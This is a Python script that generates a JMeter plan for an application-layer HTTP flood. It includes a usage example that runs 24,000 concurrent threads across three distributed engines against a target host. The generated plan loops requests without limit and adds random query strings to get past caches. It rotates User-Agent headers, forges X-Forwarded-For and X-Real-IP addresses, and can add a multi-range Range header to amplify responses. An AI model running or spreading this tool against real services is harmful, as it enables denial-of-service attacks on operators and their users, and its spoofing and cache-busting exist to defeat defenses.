#!/usr/bin/env python3
"""attack/gen_jmx_flood.py — 生成 JMeter 5.6 的 L7 洪泛计划（洪泛版 snowy_5000）。

和 tools/gen_jmx.py 的关系：同一套 jmx 构造器风格，去掉业务动作（登录/签到/提现），
只留「无限发请求」这一条路径，并用 __RandomString / __time 做缓存穿透，
所以能直接喂给现有 setup/run-test.sh 走 3 引擎分布式分发。

用法:
  python3 gen_jmx_flood.py flood.jmx
  # 交给现成分发脚本（3 引擎，24000 并发，10 分钟）
  ENGINES=3 REMOTE_HOSTS=host1,host2,host3 setup/run-test.sh attack/jmx/flood.jmx \
      out/flood-$(date +%s) 24000 -Jhost=app.example.com -Jport=443 -Jscheme=https \
      -Jduration=600 -Jpath=/api/webapp/shop/product/clientPage -Jtarget_tpm=0

关键属性（-J 传入，分布式时 run-test.sh 会自动复制为 -G）:
  host/port/scheme/path   目标
  duration                持续秒数
  threads                 每引擎线程数（run-test.sh 自动算，不手动传）
  keepalive               true/false
  range_ranges            >0 时加 Range 头做响应放大
  spoof_xff               true 时伪造 X-Forwarded-For
  target_tpm              >0 时用 ConstantThroughputTimer 限速（每分钟样本数）
"""
import os
import sys
import xml.etree.ElementTree as ET


def E(tag, **attrs):
    return ET.Element(tag, {k.replace("__", "-"): str(v) for k, v in attrs.items()})


def sp(parent, name, value):
    e = E("stringProp", name=name)
    e.text = str(value)
    parent.append(e)
    return e


def bp(parent, name, value):
    e = E("boolProp", name=name)
    e.text = "true" if value else "false"
    parent.append(e)
    return e


def iprop(parent, name, value):
    e = E("intProp", name=name)
    e.text = str(value)
    parent.append(e)
    return e


def dprop(parent, name, value):
    e = E("doubleProp", name=name)
    e.text = str(value)
    parent.append(e)
    return e


def ht(kids):
    h = E("hashTree")
    for node, sub in kids:
        h.append(node)
        h.append(E("hashTree") if sub is None else ht(sub))
    return h


def ep(parent, name, element_type, **kw):
    e = E("elementProp", name=name, elementType=element_type, **kw)
    parent.append(e)
    return e


def arg(parent, name, value):
    e = ep(parent, name, "Argument")
    sp(e, "Argument.name", name)
    sp(e, "Argument.value", value)
    sp(e, "Argument.metadata", "=")


def jheader(collection, name, value):
    e = ep(collection, "", "Header")
    sp(e, "Header.name", name)
    sp(e, "Header.value", value)


def build_plan():
    root = E("jmeterTestPlan", version="1.2", properties="5.0", jmeter="5.6.3")
    plan = E("TestPlan", guiclass="TestPlanGui", testclass="TestPlan",
             testname="snowy_flood", enabled="true")
    bp(plan, "TestPlan.functional_mode", False)
    bp(plan, "TestPlan.serialize_threadgroups", False)

    udv = ep(plan, "TestPlan.user_defined_variables", "Arguments",
             guiclass="ArgumentsPanel", testclass="Arguments", testname="User Defined Variables",
             enabled="true")
    coll = E("collectionProp", name="Arguments.arguments")
    udv.append(coll)
    for k, v in [
        ("host", "${__P(host,127.0.0.1)}"),
        ("port", "${__P(port,80)}"),
        ("scheme", "${__P(scheme,http)}"),
        ("path", "${__P(path,/)}"),
        ("nonce", ""),
    ]:
        arg(coll, k, v)
    sp(plan, "TestPlan.user_define_classpath", "")

    # HTTP 默认
    d = E("ConfigTestElement", guiclass="HttpDefaultsGui", testclass="ConfigTestElement",
          testname="HTTP Request Defaults", enabled="true")
    e = ep(d, "HTTPsampler.Arguments", "Arguments", guiclass="HTTPArgumentsPanel",
           testclass="Arguments", testname="User Defined Variables", enabled="true")
    e.append(E("collectionProp", name="Arguments.arguments"))
    sp(d, "HTTPSampler.domain", "${host}")
    sp(d, "HTTPSampler.port", "${port}")
    sp(d, "HTTPSampler.protocol", "${scheme}")
    sp(d, "HTTPSampler.contentEncoding", "UTF-8")
    sp(d, "HTTPSampler.implementation", "HttpClient4")
    sp(d, "HTTPSampler.connect_timeout", "5000")
    sp(d, "HTTPSampler.response_timeout", "15000")

    # 请求头：随机 UA + 禁缓存 + 可选 XFF
    hm = E("HeaderManager", guiclass="HeaderPanel", testclass="HeaderManager",
           testname="FloodHeaders", enabled="true")
    hc = E("collectionProp", name="HeaderManager.headers")
    jheader(hc, "User-Agent",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/${__Random(100,140,0)}.0.0.0 Safari/537.36")
    jheader(hc, "Accept", "*/*")
    jheader(hc, "Accept-Encoding", "identity")
    jheader(hc, "Cache-Control", "no-cache, no-store, max-age=0")
    jheader(hc, "Pragma", "no-cache")
    if os.environ.get("SPOOF_XFF", "1") == "1":
        jheader(hc, "X-Forwarded-For",
                "${__Random(1,223,0)}.${__Random(0,255,0)}.${__Random(0,255,0)}.${__Random(1,254,0)}")
        jheader(hc, "X-Real-IP",
                "${__Random(1,223,0)}.${__Random(0,255,0)}.${__Random(0,255,0)}.${__Random(1,254,0)}")
    hm.append(hc)

    # 线程组：无 think time、无 ramp，直接打满
    tg = E("ThreadGroup", guiclass="ThreadGroupGui", testclass="ThreadGroup",
           testname="FLOOD", enabled="true")
    sp(tg, "ThreadGroup.on_sample_error", "continue")
    lc = E("elementProp", name="ThreadGroup.main_controller", elementType="LoopController",
           guiclass="LoopControlPanel", testclass="LoopController", testname="Loop Controller",
           enabled="true")
    bp(lc, "LoopController.continue_forever", True)
    sp(lc, "LoopController.loops", "-1")
    tg.append(lc)
    sp(tg, "ThreadGroup.num_threads", "${__P(threads,1)}")
    sp(tg, "ThreadGroup.ramp_time", "${__P(rampup,0)}")
    bp(tg, "ThreadGroup.scheduler", True)
    sp(tg, "ThreadGroup.duration", "${__P(duration,600)}")
    sp(tg, "ThreadGroup.delay", "")
    bp(tg, "ThreadGroup.same_user_on_next_iteration", True)

    # 采样器：随机 query 穿透缓存
    sample = E("HTTPSamplerProxy", guiclass="HttpTestSampleGui", testclass="HTTPSamplerProxy",
               testname="flood", enabled="true")
    se = ep(sample, "HTTPsampler.Arguments", "Arguments", guiclass="HTTPArgumentsPanel",
            testclass="Arguments", testname="User Defined Variables", enabled="true")
    se.append(E("collectionProp", name="Arguments.arguments"))
    sp(sample, "HTTPSampler.path",
       "${path}?_=${__time()}${__RandomString(8,abcdefghijklmnopqrstuvwxyz0123456789)}")
    sp(sample, "HTTPSampler.method", "GET")
    bp(sample, "HTTPSampler.follow_redirects", False)
    bp(sample, "HTTPSampler.use_keepalive", os.environ.get("KEEPALIVE", "1") == "1")
    bp(sample, "HTTPSampler.postBodyRaw", False)

    kids = [(sample, None)]

    # 可选：Range 放大头
    if os.environ.get("RANGE_RANGES", "0") not in ("0", ""):
        rh = E("HeaderManager", guiclass="HeaderPanel", testclass="HeaderManager",
               testname="RangeHeader", enabled="true")
        rc = E("collectionProp", name="HeaderManager.headers")
        n = int(os.environ.get("RANGE_RANGES", "0"))
        jheader(rc, "Range", "bytes=" + ",".join("%d-%d" % (i, i + 1) for i in range(n)))
        rh.append(rc)
        kids.append((rh, None))

    # 可选：限速
    tpm = float(os.environ.get("TARGET_TPM", "0") or 0)
    if tpm > 0:
        t = E("ConstantThroughputTimer", guiclass="TestBeanGUI",
              testclass="ConstantThroughputTimer", testname="TargetTPS", enabled="true")
        dprop(t, "throughput", tpm)
        iprop(t, "calcMode", 1)
        kids.append((t, None))

    root.append(ht([(plan, [
        (d, None),
        (hm, None),
        (tg, kids),
    ])]))
    return root


def _indent(elem, level=0):
    pad = "\n" + "  " * level
    if len(elem):
        if not elem.text or not elem.text.strip():
            elem.text = pad + "  "
        for child in list(elem):
            _indent(child, level + 1)
            if not child.tail or not child.tail.strip():
                child.tail = pad + "  "
        last = list(elem)[-1]
        last.tail = pad
    if level and (not elem.tail or not elem.tail.strip()):
        elem.tail = pad


def suggest(init_path):
    """读 conf/init.json，打印能直接粘的 run-test.sh 命令（JMeter 路线的初始化加载）。"""
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    from lib import config as cfg_mod  # noqa: E402
    cfg = cfg_mod.load(init_path)
    tgt = cfg_mod.build_target(cfg)
    paths = [str(p) for p in (cfg.get("paths") or ["/"])]
    scheme = "https" if tgt["tls"] else "http"
    base = ("ENGINES=3 REMOTE_HOSTS=h1,h2,h3 setup/run-test.sh jmx/flood.jmx "
            "out/flood-$(date +%%Y%%m%%d-%%H%%M%%S) 24000 "
            "-Jhost=%s -Jport=%d -Jscheme=%s -Jduration=600 "
            "-Jpath=%s" % (tgt["host"], tgt["port"], scheme, paths[0]))
    print(""
          "\n# 目标来自 %s：%s://%s:%d\n# 热点 path 共 %d 条，逐条替换 -Jpath= 即可："
          % (os.path.abspath(init_path), scheme, tgt["host"], tgt["port"], len(paths)))
    for p in paths:
        print("#   -Jpath=%s" % p)
    print("\n%s\n" % base)


def main():
    argv = [a for a in sys.argv[1:]]
    init_path = None
    if "--init" in argv:
        idx = argv.index("--init")
        if idx + 1 >= len(argv):
            print("ERROR: --init 后面要给文件路径", file=sys.stderr)
            return 2
        init_path = argv[idx + 1]
        del argv[idx:idx + 2]
    if not argv:
        print(__doc__)
        return 2
    out = argv[0]
    if os.path.dirname(out):
        os.makedirs(os.path.dirname(out), exist_ok=True)
    root = build_plan()
    _indent(root)
    ET.ElementTree(root).write(out, encoding="UTF-8", xml_declaration=True)
    ET.parse(out)  # 结构自校验：非法 jmx 立刻炸
    print("generated and parsed OK:", out)
    if init_path:
        suggest(init_path)
    return 0


if __name__ == "__main__":
    sys.exit(main())